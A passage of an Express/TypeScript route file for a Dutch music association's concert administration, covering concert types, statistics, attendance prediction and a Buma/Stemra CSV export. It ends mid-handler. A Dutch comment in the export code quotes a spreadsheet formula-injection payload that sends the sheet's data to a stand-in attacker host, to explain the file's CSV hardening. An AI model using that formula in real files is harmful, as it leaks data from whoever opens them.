import { Router, Response } from 'express';
import { v4 as uuidv4 } from 'uuid';
import db from '../database/connection';
import { authenticateToken, requireRole, AuthRequest } from '../middleware/auth';
import { asyncHandler, ApiError } from '../middleware/errorHandler';
import { validate } from '../middleware/validate';
import { withTransaction, getPaginationParams, createPaginatedResult } from '../utils/database';
import { createConcertSchema, updateConcertSchema } from '../validation/schemas';
import logger from '../utils/logger';
import { z } from 'zod';
import { wijzigingsschema } from '../utils/schema';
import { bijlageKopregel } from '../utils/contentDisposition';
import { csvRegel } from '../utils/csv';
import type { Rij } from '../database/rijen';
import { getal, gevuldeLijst, lijst, tekst, verplicht, verzoek } from '../utils/velden';

const router = Router();

// Default concert types (used when association has no custom types)
const DEFAULT_CONCERT_TYPES = [
  { value: 'concert', label: 'Concert' },
  { value: 'christmas', label: 'Kerstconcert' },
  { value: 'summer', label: 'Zomerconcert' },
  { value: 'spring', label: 'Voorjaarsconcert' },
  { value: 'new_year', label: 'Nieuwjaarsconcert' },
  { value: 'march', label: 'Mars/Parade' },
  { value: 'competition', label: 'Concours' },
  { value: 'festival', label: 'Festival' },
  { value: 'serenade', label: 'Serenade' },
  { value: 'ceremony', label: 'Ceremonie' },
  { value: 'other', label: 'Overig' },
];

const MEDIA_TYPES = [
  { value: 'photo', label: 'Foto' },
  { value: 'video', label: 'Video' },
  { value: 'audio', label: 'Audio' },
  { value: 'poster', label: 'Poster' },
  { value: 'program', label: 'Programmaboekje' },
];

// Validation schemas
// createConcertSchema / updateConcertSchema are defined centrally in ../validation/schemas.ts

const createProgramItemSchema = z.object({
  musicTitleId: z.string().uuid().optional().nullable(),
  title: z.string().min(1, 'Titel is verplicht'),
  composer: z.string().optional(),
  arranger: z.string().optional(),
  // Geen `.default(0)`: die maakte de berekening in POST /:id/program dood.
  // Zod vult een standaard namelijk in vóór de route hem ziet, dus
  // `data.sortOrder ?? (maxOrder.max_order ?? -1) + 1` kwam nooit voorbij de
  // linkerkant en elk nieuw item kreeg volgnummer 0. Zolang niemand het
  // programma herschikte viel dat niet op - alles stond op 0 en SQLite gaf de
  // rijen in invoervolgorde terug - maar na een keer slepen kreeg elk nieuw
  // stuk volgnummer 0 en sprong het naar de kop van het programma in plaats
  // van naar de staart.
  sortOrder: z.number().int().min(0).optional(),
  notes: z.string().optional(),
  partOfSet: z.string().optional(),
});

const updateProgramItemSchema = wijzigingsschema(createProgramItemSchema);

const createMediaSchema = z.object({
  mediaType: z.string().min(1, 'Type is verplicht'),
  url: z.string().url().optional(),
  description: z.string().optional(),
});

const createAttendanceSchema = z.object({
  userId: z.string().uuid().optional().nullable(),
  memberName: z.string().min(1, 'Naam is verplicht'),
  instrumentPlayed: z.string().optional(),
  notes: z.string().optional(),
});

/**
 * @swagger
 * /concerts/types:
 *   get:
 *     summary: Get concert types and media types
 *     tags: [Concerts]
 */
router.get(
  '/types',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Get custom concert types for this association
    const customTypes = db
      .prepare(
        `
        SELECT id, value, label, sort_order
        FROM concert_types
        WHERE association_id = ?
        ORDER BY sort_order, label
    `,
      )
      .all(req.user!.associationId) as { id: string; value: string; label: string; sort_order: number }[];

    // Use custom types if available, otherwise use defaults
    const concertTypes =
      customTypes.length > 0 ? customTypes.map((t) => ({ value: t.value, label: t.label })) : DEFAULT_CONCERT_TYPES;

    res.json({
      concertTypes,
      mediaTypes: MEDIA_TYPES,
    });
  }),
);

// ==================== CONCERT TYPES CRUD ====================

/**
 * @swagger
 * /concerts/concert-types:
 *   get:
 *     summary: Get all concert types for this association (for admin)
 *     tags: [Concerts]
 */
router.get(
  '/concert-types',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const types = db
      .prepare(
        `
        SELECT id, value, label, sort_order
        FROM concert_types
        WHERE association_id = ?
        ORDER BY sort_order, label
    `,
      )
      .all(req.user!.associationId);

    res.json({
      types: types.map((t) => ({
        id: t.id,
        value: t.value,
        label: t.label,
        sortOrder: t.sort_order,
      })),
      defaults: DEFAULT_CONCERT_TYPES,
    });
  }),
);

const nieuwConcertTypesSchema = verzoek({
  value: verplicht('Value en label zijn verplicht.'),
  label: verplicht('Value en label zijn verplicht.'),
  sortOrder: getal(),
});

/**
 * @swagger
 * /concerts/concert-types:
 *   post:
 *     summary: Create a new concert type
 *     tags: [Concerts]
 */
router.post(
  '/concert-types',
  authenticateToken,
  requireRole('admin'),
  validate(nieuwConcertTypesSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { value, label, sortOrder } = req.body;

    // Check for duplicate value
    const existing = db
      .prepare(
        `
        SELECT id FROM concert_types WHERE association_id = ? AND value = ?
    `,
      )
      .get(req.user!.associationId, value);

    if (existing) {
      throw new ApiError(409, 'Een concert type met deze waarde bestaat al.');
    }

    const id = uuidv4();
    const order = sortOrder ?? 0;

    db.prepare(
      `
        INSERT INTO concert_types (id, association_id, value, label, sort_order)
        VALUES (?, ?, ?, ?, ?)
    `,
    ).run(id, req.user!.associationId, value, label, order);

    logger.info(`Concert type created: ${label}`, { id, createdBy: req.user!.id });

    res.status(201).json({
      id,
      value,
      label,
      sortOrder: order,
      message: 'Concert type aangemaakt.',
    });
  }),
);

const wijzigConcertTypesSchema = verzoek({ value: tekst(), label: tekst(), sortOrder: getal() });

/**
 * @swagger
 * /concerts/concert-types/{id}:
 *   put:
 *     summary: Update a concert type
 *     tags: [Concerts]
 */
router.put(
  '/concert-types/:id',
  authenticateToken,
  requireRole('admin'),
  validate(wijzigConcertTypesSchema),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { value, label, sortOrder } = req.body;

    const existing = db
      .prepare(
        `
        SELECT * FROM concert_types WHERE id = ? AND association_id = ?
    `,
      )
      .get(req.params.id, req.user!.associationId);

    if (!existing) {
      throw new ApiError(404, 'Concert type niet gevonden.');
    }

    // Check for duplicate value (if changing)
    if (value && value !== (existing as any).value) {
      const duplicate = db
        .prepare(
          `
            SELECT id FROM concert_types WHERE association_id = ? AND value = ? AND id != ?
        `,
        )
        .get(req.user!.associationId, value, req.params.id);

      if (duplicate) {
        throw new ApiError(409, 'Een concert type met deze waarde bestaat al.');
      }
    }

    db.prepare(
      `
        UPDATE concert_types SET
            value = COALESCE(?, value),
            label = COALESCE(?, label),
            sort_order = COALESCE(?, sort_order)
        WHERE id = ?
    `,
    ).run(value, label, sortOrder, req.params.id);

    logger.info(`Concert type updated: ${req.params.id}`, { updatedBy: req.user!.id });

    res.json({ message: 'Concert type bijgewerkt.' });
  }),
);

/**
 * @swagger
 * /concerts/concert-types/{id}:
 *   delete:
 *     summary: Delete a concert type
 *     tags: [Concerts]
 */
router.delete(
  '/concert-types/:id',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const result = db
      .prepare(
        `
        DELETE FROM concert_types WHERE id = ? AND association_id = ?
    `,
      )
      .run(req.params.id, req.user!.associationId);

    if (result.changes === 0) {
      throw new ApiError(404, 'Concert type niet gevonden.');
    }

    logger.info(`Concert type deleted: ${req.params.id}`, { deletedBy: req.user!.id });

    res.json({ message: 'Concert type verwijderd.' });
  }),
);

/**
 * @swagger
 * /concerts/concert-types/init-defaults:
 *   post:
 *     summary: Initialize concert types with defaults
 *     tags: [Concerts]
 */
router.post(
  '/concert-types/init-defaults',
  authenticateToken,
  requireRole('admin'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Check if already has custom types
    const existingCount = db
      .prepare(
        `
        SELECT COUNT(*) as count FROM concert_types WHERE association_id = ?
    `,
      )
      .get(req.user!.associationId) as { count: number };

    if (existingCount.count > 0) {
      throw new ApiError(400, 'Er bestaan al concert types. Verwijder deze eerst.');
    }

    // Insert defaults
    withTransaction(() => {
      const stmt = db.prepare(`
            INSERT INTO concert_types (id, association_id, value, label, sort_order)
            VALUES (?, ?, ?, ?, ?)
        `);

      DEFAULT_CONCERT_TYPES.forEach((type, index) => {
        stmt.run(uuidv4(), req.user!.associationId, type.value, type.label, index);
      });
    });

    logger.info('Concert types initialized with defaults', { associationId: req.user!.associationId });

    res.status(201).json({ message: 'Standaard concert types aangemaakt.' });
  }),
);

/**
 * @swagger
 * /concerts/statistics:
 *   get:
 *     summary: Get concert statistics
 *     tags: [Concerts]
 */
router.get(
  '/statistics',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Total concerts
    const totalConcerts = db
      .prepare(
        `
        SELECT COUNT(*) as count FROM concerts WHERE association_id = ? AND deleted_at IS NULL
    `,
      )
      .get(req.user!.associationId) as { count: number };

    // Concerts per year
    const concertsPerYear = db
      .prepare(
        `
        SELECT strftime('%Y', date) as year, COUNT(*) as count
        FROM concerts
        WHERE association_id = ? AND deleted_at IS NULL
        GROUP BY strftime('%Y', date)
        ORDER BY year DESC
        LIMIT 10
    `,
      )
      .all(req.user!.associationId);

    // Most played pieces
    const mostPlayedPieces = db
      .prepare(
        `
        SELECT cp.title, COUNT(*) as play_count,
               MAX(c.date) as last_played
        FROM concert_program cp
        JOIN concerts c ON cp.concert_id = c.id
        WHERE c.association_id = ? AND c.deleted_at IS NULL
        GROUP BY LOWER(cp.title)
        ORDER BY play_count DESC
        LIMIT 20
    `,
      )
      .all(req.user!.associationId);

    // Concerts per type
    const concertsPerType = db
      .prepare(
        `
        SELECT concert_type, COUNT(*) as count
        FROM concerts
        WHERE association_id = ? AND deleted_at IS NULL AND concert_type IS NOT NULL
        GROUP BY concert_type
        ORDER BY count DESC
    `,
      )
      .all(req.user!.associationId);

    res.json({
      totalConcerts: totalConcerts.count,
      concertsPerYear: concertsPerYear.map((r) => ({
        year: r.year,
        count: r.count,
      })),
      mostPlayedPieces: mostPlayedPieces.map((r) => ({
        title: r.title,
        playCount: r.play_count,
        lastPlayed: r.last_played,
      })),
      concertsPerType: concertsPerType.map((r) => ({
        type: r.concert_type,
        count: r.count,
      })),
    });
  }),
);

/**
 * @swagger
 * /concerts/{id}/attendance-prediction:
 *   get:
 *     summary: Get predicted attendance for a concert based on historical data
 *     tags: [Concerts]
 *     parameters:
 *       - in: path
 *         name: id
 *         required: true
 *         schema:
 *           type: string
 *     responses:
 *       200:
 *         description: Attendance prediction with member-level probabilities
 */
router.get(
  '/:id/attendance-prediction',
  authenticateToken,
  requireRole('admin', 'music_committee', 'conductor'),
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { id } = req.params;

    // Get concert details
    const concert = db
      .prepare(
        `
        SELECT id, name, date, concert_type, location
        FROM concerts WHERE id = ? AND association_id = ? AND deleted_at IS NULL
    `,
      )
      .get(id, req.user!.associationId) as
      Pick<Rij<'concerts'>, 'id' | 'name' | 'date' | 'concert_type' | 'location'> | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    const concertDate = new Date(concert.date);
    const dayOfWeek = concertDate.getDay();
    const month = concertDate.getMonth() + 1;

    // Get all active members
    const members = db
      .prepare(
        `
        -- Het instrument van een lid staat niet op users maar in de
        -- koppeltabel user_instruments; een lid kan er meer dan één hebben.
        SELECT u.id, u.first_name, u.last_name,
               (SELECT GROUP_CONCAT(i.name, ', ')
                  FROM user_instruments ui
                  JOIN instruments i ON i.id = ui.instrument_id
                 WHERE ui.user_id = u.id) AS instrument
        FROM users u
        WHERE u.association_id = ? AND u.status != 'inactive' AND u.deleted_at IS NULL
    `,
      )
      .all(req.user!.associationId) as { id: string; first_name: string; last_name: string; instrument: string }[];

    // Get historical attendance for each member
    const memberPredictions: {
      memberId: string;
      memberName: string;
      instrument: string | null;
      attendanceProbability: number;
      totalConcerts: number;
      attendedConcerts: number;
      factors: { name: string; impact: number }[];
    }[] = [];

    // Get overall stats by concert type
    const typeStats = db
      .prepare(
        `
        SELECT
            COUNT(DISTINCT c.id) as total_concerts,
            COUNT(DISTINCT ca.id) as total_attendances,
            (SELECT COUNT(*) FROM users WHERE association_id = ? AND status != 'inactive' AND deleted_at IS NULL) as member_count
        FROM concerts c
        LEFT JOIN concert_attendance ca ON c.id = ca.concert_id
        WHERE c.association_id = ? AND c.concert_type = ? AND c.date < date('now')
    `,
      )
      .get(req.user!.associationId, req.user!.associationId, concert.concert_type) as
      { total_concerts: number; total_attendances: number; member_count: number } | undefined;

    // Get stats by day of week
    const dayStats = db
      .prepare(
        `
        SELECT
            COUNT(DISTINCT c.id) as total_concerts,
            COUNT(DISTINCT ca.id) as total_attendances
        FROM concerts c
        LEFT JOIN concert_attendance ca ON c.id = ca.concert_id
        WHERE c.association_id = ? AND strftime('%w', c.date) = ? AND c.date < date('now')
    `,
      )
      .get(req.user!.associationId, String(dayOfWeek)) as { total_concerts: number; total_attendances: number };

    // Get stats by season (Q1-Q4)
    const quarter = Math.ceil(month / 3);
    const seasonStats = db
      .prepare(
        `
        SELECT
            COUNT(DISTINCT c.id) as total_concerts,
            COUNT(DISTINCT ca.id) as total_attendances
        FROM concerts c
        LEFT JOIN concert_attendance ca ON c.id = ca.concert_id
        WHERE c.association_id = ?
          AND CAST((CAST(strftime('%m', c.date) AS INTEGER) + 2) / 3 AS INTEGER) = ?
          AND c.date < date('now')
    `,
      )
      .get(req.user!.associationId, quarter) as { total_concerts: number; total_attendances: number };

    for (const member of members) {
      // Get member's historical attendance
      const memberStats = db
        .prepare(
          `
            SELECT
                (SELECT COUNT(DISTINCT c.id) FROM concerts c WHERE c.association_id = ? AND c.date < date('now')) as total_concerts,
                COUNT(DISTINCT ca.concert_id) as attended_concerts
            FROM concert_attendance ca
            JOIN concerts c ON ca.concert_id = c.id
            WHERE c.association_id = ? AND (ca.user_id = ? OR ca.member_name = ?)
        `,
        )
        .get(
          req.user!.associationId,
          req.user!.associationId,
          member.id,
          `${member.first_name} ${member.last_name}`,
        ) as { total_concerts: number; attended_concerts: number };

      // Base probability from personal history
      const personalRate =
        memberStats.total_concerts > 0 ? memberStats.attended_concerts / memberStats.total_concerts : 0.7; // Default assumption for new members

      // Adjust for concert type (if we have data)
      let typeAdjustment = 0;
      if (typeStats && typeStats.total_concerts > 0 && typeStats.member_count > 0) {
        const expectedPerConcert = typeStats.total_attendances / typeStats.total_concerts / typeStats.member_count;
        typeAdjustment = (expectedPerConcert - 0.7) * 0.2;
      }

      // Adjust for day of week
      let dayAdjustment = 0;
      if (dayStats && dayStats.total_concerts > 0) {
        const dayRate = dayStats.total_attendances / dayStats.total_concerts / members.length;
        dayAdjustment = (dayRate - 0.7) * 0.1;
      }

      // Adjust for season
      let seasonAdjustment = 0;
      if (seasonStats && seasonStats.total_concerts > 0) {
        const seasonRate = seasonStats.total_attendances / seasonStats.total_concerts / members.length;
        seasonAdjustment = (seasonRate - 0.7) * 0.1;
      }

      // Calculate final probability (clamped between 0.05 and 0.99)
      const rawProbability = personalRate + typeAdjustment + dayAdjustment + seasonAdjustment;
      const probability = Math.max(0.05, Math.min(0.99, rawProbability));

      const factors: { name: string; impact: number }[] = [];
      if (Math.abs(typeAdjustment) > 0.01) {
        factors.push({
          name: `Concert type: ${concert.concert_type || 'onbekend'}`,
          impact: Math.round(typeAdjustment * 100),
        });
      }
      if (Math.abs(dayAdjustment) > 0.01) {
        const dayNames = ['zondag', 'maandag', 'dinsdag', 'woensdag', 'donderdag', 'vrijdag', 'zaterdag'];
        factors.push({ name: `Dag: ${dayNames[dayOfWeek]}`, impact: Math.round(dayAdjustment * 100) });
      }
      if (Math.abs(seasonAdjustment) > 0.01) {
        const seasonNames = ['Q1 (jan-mrt)', 'Q2 (apr-jun)', 'Q3 (jul-sep)', 'Q4 (okt-dec)'];
        factors.push({ name: `Seizoen: ${seasonNames[quarter - 1]}`, impact: Math.round(seasonAdjustment * 100) });
      }

      memberPredictions.push({
        memberId: member.id,
        memberName: `${member.first_name} ${member.last_name}`,
        instrument: member.instrument,
        attendanceProbability: Math.round(probability * 100) / 100,
        totalConcerts: memberStats.total_concerts,
        attendedConcerts: memberStats.attended_concerts,
        factors,
      });
    }

    // Sort by probability descending
    memberPredictions.sort((a, b) => b.attendanceProbability - a.attendanceProbability);

    // Calculate aggregate predictions
    const expectedAttendance = memberPredictions.reduce((sum, m) => sum + m.attendanceProbability, 0);
    const highConfidenceYes = memberPredictions.filter((m) => m.attendanceProbability >= 0.8).length;
    const highConfidenceNo = memberPredictions.filter((m) => m.attendanceProbability <= 0.2).length;
    const uncertain = memberPredictions.filter(
      (m) => m.attendanceProbability > 0.2 && m.attendanceProbability < 0.8,
    ).length;

    // Group by instrument
    const byInstrument: Record<string, { expected: number; total: number }> = {};
    for (const m of memberPredictions) {
      const inst = m.instrument || 'Onbekend';
      if (!byInstrument[inst]) {
        byInstrument[inst] = { expected: 0, total: 0 };
      }
      byInstrument[inst].expected += m.attendanceProbability;
      byInstrument[inst].total += 1;
    }

    res.json({
      concert: {
        id: concert.id,
        name: concert.name,
        date: concert.date,
        concertType: concert.concert_type,
        location: concert.location,
      },
      prediction: {
        expectedAttendance: Math.round(expectedAttendance),
        totalMembers: members.length,
        confidenceBreakdown: {
          highConfidenceYes,
          highConfidenceNo,
          uncertain,
        },
        byInstrument: Object.entries(byInstrument)
          .map(([instrument, stats]) => ({
            instrument,
            expected: Math.round(stats.expected * 10) / 10,
            total: stats.total,
          }))
          .sort((a, b) => b.expected - a.expected),
      },
      members: memberPredictions,
    });
  }),
);

/**
 * @swagger
 * /concerts/piece-history/{title}:
 *   get:
 *     summary: Get when a specific piece was last played
 *     tags: [Concerts]
 */
router.get(
  '/piece-history/:title',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const title = decodeURIComponent(req.params.title);

    const history = db
      .prepare(
        `
        SELECT c.id, c.name as concert_name, c.date, c.location, cp.notes
        FROM concert_program cp
        JOIN concerts c ON cp.concert_id = c.id
        WHERE c.association_id = ? AND c.deleted_at IS NULL AND LOWER(cp.title) = LOWER(?)
        ORDER BY c.date DESC
    `,
      )
      .all(req.user!.associationId, title);

    res.json({
      title,
      playCount: history.length,
      lastPlayed: history.length > 0 ? (history[0] as any).date : null,
      history: history.map((h) => ({
        concertId: h.id,
        concertName: h.concert_name,
        date: h.date,
        location: h.location,
        notes: h.notes,
      })),
    });
  }),
);

/**
 * @swagger
 * /concerts/buma-stemra-export:
 *   get:
 *     summary: Export played pieces for Buma/Stemra report
 *     tags: [Concerts]
 *     parameters:
 *       - in: query
 *         name: startDate
 *         schema:
 *           type: string
 *           format: date
 *         description: Start date of the period (YYYY-MM-DD)
 *       - in: query
 *         name: endDate
 *         schema:
 *           type: string
 *           format: date
 *         description: End date of the period (YYYY-MM-DD)
 */
router.get(
  '/buma-stemra-export',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    // Default to last year if no dates provided
    const today = new Date();
    const oneYearAgo = new Date(today.getFullYear() - 1, today.getMonth(), today.getDate());

    // `req.query.startDate as string` liegt. Express levert een array bij twee
    // keer dezelfde parameter (?startDate=a&startDate=b) en een object bij de
    // haakjesvorm (?startDate[x]=1), en er zit geen datumcontrole tussen, dus
    // die waarde ging zo de SQL-binding in. Bij een object weigerde sql.js hem
    // en kreeg de gebruiker een foutmelding 500 in plaats van zijn aangifte;
    // bij een array werd hij als blob gebonden, wat stilzwijgend een lege
    // aangifte opleverde met "[object Object]"-achtige rommel in de periode en
    // in de bestandsnaam.
    //
    // Alleen tekst telt daarom als opgegeven; al het andere valt terug op de
    // standaardperiode van een jaar. Een onbruikbare datumtékst blijft wel
    // gewoon doorgaan: die hoort in de periode-regel en in de bestandsnaam te
    // belanden zoals hij is ingevoerd, en csvVeld en bijlageKopregel maken hem
    // daar onschadelijk.
    const queryTekst = (waarde: unknown): string | undefined =>
      typeof waarde === 'string' && waarde.length > 0 ? waarde : undefined;

    const startDate = queryTekst(req.query.startDate) ?? oneYearAgo.toISOString().split('T')[0];
    const endDate = queryTekst(req.query.endDate) ?? today.toISOString().split('T')[0];

    // Get all concerts and their program items within the date range
    const pieces = db
      .prepare(
        `
        SELECT
            c.name as concert_name,
            c.date as concert_date,
            c.location as concert_location,
            cp.title,
            COALESCE(cp.composer, mt.composer) as composer,
            COALESCE(cp.arranger, mt.arranger) as arranger,
            COALESCE(mt.duration_seconds, 0) as duration_seconds
        FROM concerts c
        JOIN concert_program cp ON c.id = cp.concert_id
        LEFT JOIN music_titles mt ON cp.music_title_id = mt.id
        WHERE c.association_id = ? AND c.deleted_at IS NULL
          AND c.date >= ?
          AND c.date <= ?
        ORDER BY c.date ASC, cp.sort_order ASC
    `,
      )
      .all(req.user!.associationId, startDate, endDate) as any[];

    // Format duration as MM:SS
    const formatDuration = (seconds: number): string => {
      if (!seconds || seconds <= 0) return '';
      const mins = Math.floor(seconds / 60);
      const secs = seconds % 60;
      return `${mins}:${secs.toString().padStart(2, '0')}`;
    };

    // De gegevensrijen wikkelden de tekstvelden zelf in aanhalingstekens en
    // verdubbelden die erin ook - structureel klopte dat. Maar geen van de
    // velden werd tegen een formule beschermd: een stuktitel of concertnaam die
    // met `=`, `+`, `-` of `@` begint wordt door Excel uitgevoerd zodra iemand
    // deze aangifte opent, en `=HYPERLINK("http://kwaad/"&A1,"klik")` haalt de
    // hele lijst dan naar buiten terwijl de gebruiker alleen een link ziet.
    // Aanhalingstekens houden dat niet tegen; die zijn CSV-syntaxis en worden
    // bij het inlezen weggehaald voordat de cel geevalueerd wordt.
    //
    // De samenvatting onderaan werd bovendien helemaal niet gequoot, en
    // `startDate`/`endDate` komen ongefilterd uit de queryreeks - er zit geen
    // datumcontrole tussen. Een komma daarin schoof de regel Periode een kolom
    // op, en `=1+1` als startDate werd een formule in de aangifte.
    //
    // Komma blijft het scheidingsteken: Buma/Stemra en iedereen die deze export
    // al inleest verwacht die, en overstappen op een puntkomma zou hun import
    // breken.
    const regels: string[] = [csvRegel(['Concert', 'Datum', 'Locatie', 'Titel', 'Componist', 'Arrangeur', 'Duur'])];

    for (const piece of pieces) {
      regels.push(
        csvRegel([
          piece.concert_name || '',
          piece.concert_date || '',
          piece.concert_location || '',
          piece.title || '',
          piece.composer || '',
          piece.arranger || '',
          formatDuration(piece.duration_seconds),
        ]),
      );
    }

    // Add summary at the end
    const totalPieces = pieces.length;
    const uniqueConcerts = new Set(pieces.map((p) => p.concert_date + p.concert_name)).size;
    const totalDuration = pieces.reduce((sum, p) => sum + (p.duration_seconds || 0), 0);

    // De lege regel scheidt de samenvatting van de gegevens, zoals voorheen.
    regels.push('');
    regels.push(csvRegel(['Periode', `${startDate} t/m ${endDate}`]));
    regels.push(csvRegel(['Totaal concerten', uniqueConcerts]));
    regels.push(csvRegel(['Totaal stukken', totalPieces]));
    regels.push(csvRegel(['Totale speelduur', formatDuration(totalDuration)]));

    const csv = regels.join('\n') + '\n';

    // startDate en endDate komen ongefilterd uit de queryreeks - er zit geen
    // datumcontrole tussen - dus wat de client stuurt belandt zo in de
    // bestandsnaam. Met de hand samengesteld kwam een teken tot U+00FF daarin
    // bij de browser aan als vervangingsteken, en weigerde Node bij een teken
    // daarboven de hele kopregel met ERR_INVALID_CHAR: dan kreeg de gebruiker
    // een foutmelding 500 in plaats van zijn export.
    const filename = `buma_stemra_${startDate}_${endDate}.csv`;
    res.setHeader('Content-Type', 'text/csv; charset=utf-8');
    res.setHeader('Content-Disposition', bijlageKopregel(filename, 'buma-stemra.csv'));

    // Add BOM for Excel UTF-8 compatibility
    res.send('\ufeff' + csv);
  }),
);

// ==================== CONCERTS ====================

/**
 * @swagger
 * /concerts:
 *   get:
 *     summary: Get all concerts
 *     tags: [Concerts]
 */
router.get(
  '/',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const { page, limit, offset } = getPaginationParams(req.query);
    const search = req.query.search as string | undefined;
    const year = req.query.year as string | undefined;
    const concertType = req.query.concertType as string | undefined;

    let whereClause = 'WHERE c.association_id = ? AND c.deleted_at IS NULL';
    const params: unknown[] = [req.user!.associationId];

    if (search) {
      whereClause += ` AND (LOWER(c.name) LIKE ? OR LOWER(c.location) LIKE ?)`;
      const searchTerm = `%${search.toLowerCase()}%`;
      params.push(searchTerm, searchTerm);
    }

    if (year) {
      whereClause += ` AND strftime('%Y', c.date) = ?`;
      params.push(year);
    }

    if (concertType) {
      whereClause += ' AND c.concert_type = ?';
      params.push(concertType);
    }

    const countResult = db
      .prepare(
        `
        SELECT COUNT(*) as total FROM concerts c ${whereClause}
    `,
      )
      .get(...params) as { total: number };

    const concerts = db
      .prepare(
        `
        SELECT c.*,
               (SELECT COUNT(*) FROM concert_program WHERE concert_id = c.id) as program_count,
               (SELECT COUNT(*) FROM concert_attendance WHERE concert_id = c.id) as attendance_count,
               (SELECT COUNT(*) FROM concert_media WHERE concert_id = c.id) as media_count,
               u.first_name as created_by_first_name, u.last_name as created_by_last_name
        FROM concerts c
        LEFT JOIN users u ON c.created_by = u.id
        ${whereClause}
        ORDER BY c.date DESC
        LIMIT ? OFFSET ?
    `,
      )
      .all(...params, limit, offset);

    const result = concerts.map((concert) => ({
      id: concert.id,
      name: concert.name,
      date: concert.date,
      endDate: concert.end_date,
      location: concert.location,
      venueType: concert.venue_type,
      concertType: concert.concert_type,
      description: concert.description,
      notes: concert.notes,
      programCount: concert.program_count,
      attendanceCount: concert.attendance_count,
      mediaCount: concert.media_count,
      // Accessibility fields for list view (summary)
      wheelchairSpaces: concert.wheelchair_spaces,
      companionSpaces: concert.companion_spaces,
      hearingLoopAvailable: concert.hearing_loop_available === 1,
      hasAccessibilityInfo: !!(
        concert.wheelchair_spaces ||
        concert.companion_spaces ||
        concert.hearing_loop_available ||
        concert.accessible_parking_info ||
        concert.accessibility_info
      ),
      createdBy: concert.created_by
        ? {
            id: concert.created_by,
            firstName: concert.created_by_first_name,
            lastName: concert.created_by_last_name,
          }
        : null,
      createdAt: concert.created_at,
      updatedAt: concert.updated_at,
    }));

    res.json(createPaginatedResult(result, countResult.total, page, limit));
  }),
);

/**
 * @swagger
 * /concerts/years:
 *   get:
 *     summary: Get list of years with concerts
 *     tags: [Concerts]
 */
router.get(
  '/years',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const years = db
      .prepare(
        `
        SELECT DISTINCT strftime('%Y', date) as year
        FROM concerts
        WHERE association_id = ? AND deleted_at IS NULL
        ORDER BY year DESC
    `,
      )
      .all(req.user!.associationId);

    res.json(years.map((y) => y.year));
  }),
);

/**
 * @swagger
 * /concerts/{id}:
 *   get:
 *     summary: Get single concert with full details
 *     tags: [Concerts]
 */
router.get(
  '/:id',
  authenticateToken,
  asyncHandler(async (req: AuthRequest, res: Response) => {
    const concert = db
      .prepare(
        `
        SELECT c.*, u.first_name as created_by_first_name, u.last_name as created_by_last_name
        FROM concerts c
        LEFT JOIN users u ON c.created_by = u.id
        WHERE c.id = ? AND c.association_id = ? AND c.deleted_at IS NULL
    `,
      )
      .get(req.params.id, req.user!.associationId) as
      (Rij<'concerts'> & { created_by_first_name: string | null; created_by_last_name: string | null }) | undefined;

    if (!concert) {
      throw new ApiError(404, 'Concert niet gevonden.');
    }

    // Get program
    const program = db
      .prepare(
        `
        SELECT cp.*,
               mt.youtube_url,
               mt.duration_seconds,
               COALESCE(cp.composer, mt.composer) as resolved_composer
        FROM concert_program cp
        LEFT JOIN music_titles mt ON cp.music_title_id = mt.id
        WHERE cp.concert_id = ?
        ORDER BY cp.sort_order
    `,
      )
      .all(req.params.id);

    // Get media
    const media = db
      .prepare(
        `
        SELECT cm.*, u.first_name, u.last_name
        FROM concert_media cm
        LEFT JOIN users u ON cm.uploaded_by = u.id
        WHERE cm.concert_id = ?
        ORDER BY cm.created_at DESC
    `,
      )
      .all(req.params.id);

    // Get attendance
    const attendance = db
      .prepare(
        `
        SELECT ca.*, u.first_name, u.last_name, u.email
        FROM concert_attendance ca
        LEFT JOIN users u ON ca.user_id = u.id
        WHERE ca.concert_id = ?
        ORDER BY ca.member_name
    `,
      )
      .all(req.params.id);

    res.json({
      id: concert.id,
      name: concert.name,
      date: concert.date,
      endDate: concert.end_date,
      location: concert.location,
      venueType: concert.venue_type,
      concertType: concert.concert_type,
      description: concert.description,
      notes: concert.notes,
      // Accessibility fields
      wheelchairSpaces: concert.wheelchair_spaces,
      companionSpaces: concert.companion_spaces,
      hearingLoopAvailable: concert.hearing_loop_available === 1,
      accessibleParkingInfo: concert.accessible_parking_info,
      accessibilityInfo: concert.accessibility_info,
      accessibilityContactEmail: concert.accessibility_contact_email,
      accessibilityContactPhone: concert.accessibility_contact_phone,
      createdBy: concert.created_by
        ? {
            id: concert.created_by,
            firstName: concert.created_by_first_name,
            lastName: concert.created_by_last_name,
          }
        : null,
      createdAt: concert.created_at,
      updatedAt: concert.updated_at,
      program: program.map((p) => ({
        id: p.id,
        musicTitleId: p.music_title_id,
        title: p.title,
        composer: p.resolved_composer || p.composer,
        arranger: p.arranger,
        sortOrder: p.sort_order,
        notes: p.notes,
        partOfSet: p.part_of_set,
        youtubeUrl: p.youtube_url,
        durationSeconds: p.duration_seconds,
      })),
      media: media.map((m) => ({
        id: m.id,
        mediaType: m.media_type,
        url: m.url,
        filePath: m.file_path,
        description: m.description,
        uploadedBy: m.uploaded_by
          ? {
              id: m.uploaded_by,
              firstName: m.first_name,
              lastName: m.last_name,
            }
          : null,
        createdAt: m.created_at,
      })),
      attendance: attendance.map((a) => ({
        id: a.id,
        user: a.user_id
          ? {
              id: a.user_id,
              firstName: a.first_name,
              lastName: a.last_name,
              email: a.email,
            }
          : null,
        memberName: a.member_name,
        instrumentPlayed: a.instrument_played,
        notes: a.notes,
      })),
    });
  }),
);

/**
 * @swagger
 * /concerts:
 *   post:
 *     summary: Create new concert
 *     tags: [Concerts]
 */
router.post(
  '/',
  authenticateToken,
  requireRole('admin', 'music_committee'),
  validate(createConcertSchema),
